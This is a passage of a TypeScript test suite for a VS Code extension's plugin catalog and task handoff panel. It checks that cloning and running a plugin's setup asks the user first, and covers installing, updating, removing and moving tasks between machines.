  const asked: { m: string; detail: string }[] = [];
  let answer: string | undefined;
  vscodeStub.window.showWarningMessage = async (m: string, o: { detail: string }) => (asked.push({ m, detail: o.detail }), answer);
  vscodeStub.window.showInformationMessage = async (_m: string, _o: unknown, ...items: string[]) => items[items.length - 1];

  assert.deepEqual(await p.rpc.$pluginCatalog(), { online: true, plugins: [{ name: 'kit', title: 'kit', needs: [], gets: [], description: 'A kit of agents', repo: 'https://example.test/kit.git', setup: ['node make-lib.js'], installed: null, publisher: null, icon: null }] }, 'not on GitHub and not installed: no picture to read');
  const before = await p.rpc.$pluginDetails({ name: 'kit' });
  assert.deepEqual([before.readme, before.web, before.dir], [null, null, dir], 'nothing to read it from yet');
  await assert.rejects(p.rpc.$pluginDetails({ name: 'nope' }), /The plugin catalog has no nope/);

  answer = undefined;
  assert.deepEqual(await p.rpc.$installPlugin({ from: 'catalog', value: 'kit' }), { added: null }, 'not allowed: nothing installed');
  assert.ok(!fs.existsSync(dir));
  assert.equal(asked[0]!.m, 'Install kit from https://example.test/kit.git?');
  assert.match(asked[0]!.detail, new RegExp(`cloned into ${dir.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}, and then runs there, as you:\\n\\n  node make-lib\\.js`));

  answer = 'Install';
  assert.deepEqual(await p.rpc.$installPlugin({ from: 'catalog', value: 'kit' }), { added: 'kit' });
  assert.match(fs.readFileSync(file, 'utf8'), /# version 1/, 'cloned and set up');
  assert.match(fs.readFileSync(path.join(ws, '.claudestrator', 'config.yaml'), 'utf8'), /libraries:\s*\n\s*- ~\/\.claudestrator\/plugins\/kit\n/, 'listed in this project, as asked, from ~ so a teammate who installed it has it too');
  assert.equal((await p.rpc.$pluginCatalog()).plugins[0]!.installed, 'listed');
  await assert.rejects(p.rpc.$installPlugin({ from: 'catalog', value: 'nope' }), /The plugin catalog has no nope/);
  // Installed, its popup is read from its clone: read again, not kept from before.
  const shot = `data:image/png;base64,${Buffer.from('89504e470d0a1a0a', 'hex').toString('base64')}`;
  const after = await p.rpc.$pluginDetails({ name: 'kit' });
  assert.deepEqual([after.installed, after.readme, after.images, after.icon], ['listed', '# kit\n\n![shot](cs-img:0)', [shot], shot]);
  assert.match(after.updated ?? '', /^\d{4}-/);
  assert.equal((await p.rpc.$pluginCatalog()).plugins[0]!.icon, shot, 'its picture on its card, from the clone');
  assert.deepEqual(await p.rpc.$pluginStates(), { [file]: { icon: shot, title: null, publisher: null, running: false } });

  assert.deepEqual(await p.rpc.$pluginUpdates(), { [file]: { behind: 0 } });
  const redrawn = Buffer.from('89504e470d0a1a0a00', 'hex');
  kit.commit('2\n', redrawn);
  assert.deepEqual(await p.rpc.$pluginUpdates(), { [file]: { behind: 0 } }, 'looked at a moment ago: not fetched again');

  answer = undefined;
  assert.deepEqual(await p.rpc.$updatePlugin({ file }), { updated: false });
  assert.match(fs.readFileSync(file, 'utf8'), /# version 1/);
  answer = 'Update';
  assert.deepEqual(await p.rpc.$updatePlugin({ file }), { updated: true });
  assert.match(asked.at(-1)!.detail, /pulled from https:\/\/example\.test\/kit\.git[\s\S]*runs there again, as you:\n\n {2}node make-lib\.js/);
  assert.match(fs.readFileSync(file, 'utf8'), /# version 2/, 'pulled, and set up again');
  assert.equal((await p.rpc.$pluginCatalog()).plugins[0]!.icon, `data:image/png;base64,${redrawn.toString('base64')}`, 'its card shows the picture it was updated to');
  assert.deepEqual(await p.rpc.$pluginUpdates(), { [file]: { behind: 0 } });
  await assert.rejects(p.rpc.$updatePlugin({ file: path.join(ws, 'library.yaml') }), /was not installed from git/);

  // Taken off the list only: the folder stays, and the catalog lists it again without cloning it.
  answer = 'Remove';
  assert.deepEqual(await p.rpc.$removeLibrary({ file, scope: 'project' }), { removed: true });
  assert.match(asked.at(-1)!.detail, /installed from https:\/\/example\.test\/kit\.git/);
  assert.ok(fs.existsSync(file));
  assert.equal((await p.rpc.$pluginCatalog()).plugins[0]!.installed, 'cloned');
  const questions = asked.length;
  assert.deepEqual(await p.rpc.$installPlugin({ from: 'catalog', value: 'kit' }), { added: 'kit' });
  assert.equal(asked.length, questions, 'nothing to clone or run: not asked');

  answer = 'Remove and delete its folder';
  assert.deepEqual(await p.rpc.$removeLibrary({ file, scope: 'project' }), { removed: true });
  assert.ok(!fs.existsSync(dir), 'and its folder gone');
});

test('panel: a repository you name is cloned with nothing run; one with no library, or a folder of that name from elsewhere, is refused', { skip: process.platform === 'win32' }, async (t) => {
  pluginCatalogHere(t);
  const ws = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-install-ws-')));
  fs.mkdirSync(path.join(ws, '.claudestrator'));
  const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, { orch: { root: ws, background: { cliLauncher: () => null } }, context: { subscriptions: [] } });
  const asked: string[] = [];
  vscodeStub.window.showWarningMessage = async (_m: string, o: { detail: string }) => (asked.push(o.detail), 'Install');
  vscodeStub.window.showInformationMessage = async (_m: string, _o: unknown, ...items: string[]) => items[0];
  const dir = path.join(os.homedir(), '.claudestrator', 'plugins', 'kit');

  await assert.rejects(p.rpc.$installPlugin({ from: 'url', value: 'https://example.test/kit.git' }), /has no library\.yaml: it is not a Claudestrator plugin/);
  assert.match(asked[0]!, /Nothing in it runs to install it/);
  assert.ok(!fs.existsSync(dir), 'nothing left behind');
  await assert.rejects(p.rpc.$installPlugin({ from: 'url', value: '/etc' }), /A git repository is/);

  // A folder of that name, cloned from another repository.
  const { execFileSync } = require('child_process') as typeof import('child_process');
  fs.mkdirSync(dir, { recursive: true });
  execFileSync('git', ['init', '-q'], { cwd: dir });
  execFileSync('git', ['remote', 'add', 'origin', 'https://other.test/kit.git'], { cwd: dir });
  fs.writeFileSync(path.join(dir, 'library.yaml'), 'agents: {}\n');
  await assert.rejects(p.rpc.$installPlugin({ from: 'catalog', value: 'kit' }), /holds another plugin of that name, from https:\/\/other\.test\/kit\.git: remove it first/);
  fs.rmSync(dir, { recursive: true, force: true });
});

test('panel: a plugin of the catalog listed from a folder of yours (cloned over ssh, or a plugin of its name) is installed, not offered again', { skip: process.platform === 'win32' }, async (t) => {
  const { execFileSync } = require('child_process') as typeof import('child_process');
  const realFetch = globalThis.fetch;
  globalThis.fetch = (async () => new Response(JSON.stringify({ plugins: [{ name: 'githor', repo: 'https://github.com/appstead/githor.git', setup: [] }, { name: 'prowl', repo: 'https://github.com/appstead/prowl.git', setup: [] }, { name: 'other', repo: 'https://github.com/appstead/other.git', setup: [] }] }))) as unknown as typeof fetch;
  t.after(() => (globalThis.fetch = realFetch));
  const ws = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-listed-ws-')));
  fs.mkdirSync(path.join(ws, '.claudestrator'));
  const mine = path.join(ws, 'mine', 'githor');
  fs.mkdirSync(mine, { recursive: true });
  execFileSync('git', ['init', '-q'], { cwd: mine });
  execFileSync('git', ['remote', 'add', 'origin', 'git@github.com:appstead/githor.git'], { cwd: mine });
  fs.writeFileSync(path.join(mine, 'library.yaml'), 'agents: {}\n');
  const named = path.join(ws, 'mine', 'review');
  fs.mkdirSync(named, { recursive: true });
  fs.writeFileSync(path.join(named, 'library.yaml'), 'plugin:\n  name: prowl\nagents: {}\n');
  fs.writeFileSync(path.join(ws, '.claudestrator', 'config.yaml'), 'libraries: [../mine/githor, ../mine/review]\n');
  const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, { orch: { root: ws, background: { cliLauncher: () => null } }, context: { subscriptions: [] } });
  const cards = (await p.rpc.$pluginCatalog()).plugins.map((c) => [c.name, c.installed, c.publisher]);
  assert.deepEqual(cards, [['githor', 'listed', 'appstead'], ['prowl', 'listed', 'appstead'], ['other', null, 'appstead']]);
});

test("panel: Return sends a task back to the machine it came from, as the laptop takes it; one begun here has none to go to", async () => {
  const { workspace, git } = await import('../../core/test/helpers/e2e');
  const { BRANCH, commit, plannedJournal, taskFolder } = await import('../../core/test/helpers/handoff');
  const { TaskService } = await import('../../core/src/store');
  const { readOffer } = await import('../../core/src/handoff-offer');
  const ws = workspace(['api'], '');
  const api = path.join(ws, 'api');
  git(api, 'config', 'user.name', 't');
  git(api, 'config', 'user.email', 't@t');
  git(api, 'checkout', '-q', '-b', BRANCH);
  fs.writeFileSync(path.join(api, 'bets.txt'), 'cap\n');
  git(api, 'add', '.');
  commit(api, 'cap bets');
  const { dir } = taskFolder(ws);
  fs.rmSync(path.join(dir, '.lock'));
  fs.rmSync(path.join(dir, 'run.lease'));
  fs.writeFileSync(path.join(dir, 'events.ndjson'), plannedJournal());
  const layout = workspaceLayout(ws);
  const svc = new TaskService({ layout });
  const engine = { svc, layout, workspace: ws, isRunning: () => false, stop: async () => {}, settled: async () => {}, resume: async () => {}, config: async () => ({ repos: {}, baseBranch: 'main' }) };
  const p = integrationsPanel({ engine, engineOf: () => engine });

  await assert.rejects(p.rpc.$offerTask({ taskId: 'T-1' }), /T-1 was started here: there is no machine to return it to/);
  fs.appendFileSync(path.join(dir, 'events.ndjson'), `${JSON.stringify({ seq: 4, type: 'received', handoffId: 'b'.repeat(32), from: 'droplet', moves: [], at: '2026-12-07T10:00:00.000Z' })}\n`);
  assert.deepEqual(await p.rpc.$offerTask({ taskId: 'T-1' }), { to: 'droplet' });
  assert.equal((await readOffer({ layout, taskId: 'T-1' }))?.to, 'droplet', 'offered there, for it to take');
});

test('panel: Bring here asks first, then has the machine offer the task to this one and takes it in; Delete from the phone asks nothing more', async () => {
  const brought: unknown[] = [];
  const p = integrationsPanel({ offers: { bringHere: async (a: unknown) => (brought.push(a), { goesOn: true }) } });
  const asked: string[] = [];
  let answer: string | undefined;
  vscodeStub.window.showWarningMessage = async (text: string) => (asked.push(text), answer);
  try {
    await assert.rejects(p.rpc.$machineTake({ machine: 'box', taskId: 'T-2' }), /cancelled/);
    assert.deepEqual([asked, brought], [['Bring T-2 here from box?'], []], 'nothing without your yes');
    answer = 'Bring Here';
    assert.deepEqual(await p.rpc.$machineTake({ machine: 'box', taskId: 'T-2' }), { goesOn: true });
    assert.deepEqual(brought, [{ machine: 'box', taskId: 'T-2' }]);

    const done: string[] = [];
    const engine = { svc: { state: async () => ({ source: { kind: 'text', text: 'x' }, gitMode: 'branch', repos: [] }), runsElsewhere: async () => null, dir: () => '/state/tasks/T-1' }, isRunning: () => false, stop: async () => {}, settled: async () => {}, cleanup: async () => [], remove: async () => void done.push('remove') };
    const del = integrationsPanel({ engine });
    asked.length = 0;
    answer = undefined;
    assert.deepEqual(await del.rpc.$deleteTask({ taskId: 'T-1' }), { deleted: false }, 'from the computer: its own modal');
    assert.equal(asked.length, 1);
    assert.deepEqual(await del.rpc.$deleteTask({ taskId: 'T-1', confirmed: true }), { deleted: true }, "the phone's yes, from Telegram's dialog");
    assert.deepEqual([asked.length, done], [1, ['remove']]);
  } finally {
    delete vscodeStub.window.showWarningMessage;
  }
});
